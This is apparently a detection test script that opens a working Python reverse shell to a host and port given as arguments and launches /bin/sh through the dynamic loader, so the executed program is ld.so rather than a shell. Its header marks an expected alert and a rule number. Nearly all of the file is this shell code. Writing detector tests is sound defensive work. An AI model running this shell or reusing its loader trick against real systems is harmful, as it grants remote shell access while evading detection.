#!/bin/sh
# @file ld-so-loader.sh
# @brief Python puts the connection on its descriptors and runs the dynamic loader, which loads sh: the program that is executed is the loader and not a shell.
# @author Santiago Caicedo
#
# source: indirect execution through ld.so (ATT&CK T1218), applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: high

# Where the dynamic loader is depends on the architecture.
case "$(uname -m)" in
x86_64) loader=/lib64/ld-linux-x86-64.so.2 ;;
aarch64) loader=/lib/ld-linux-aarch64.so.1 ;;
*) exit 77 ;;
esac
[ -x "$loader" ] || exit 77
exec python3 -c 'import socket,os,sys;s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl(sys.argv[3],sys.argv[3],"/bin/sh","-i")' "$1" "$2" "$loader"
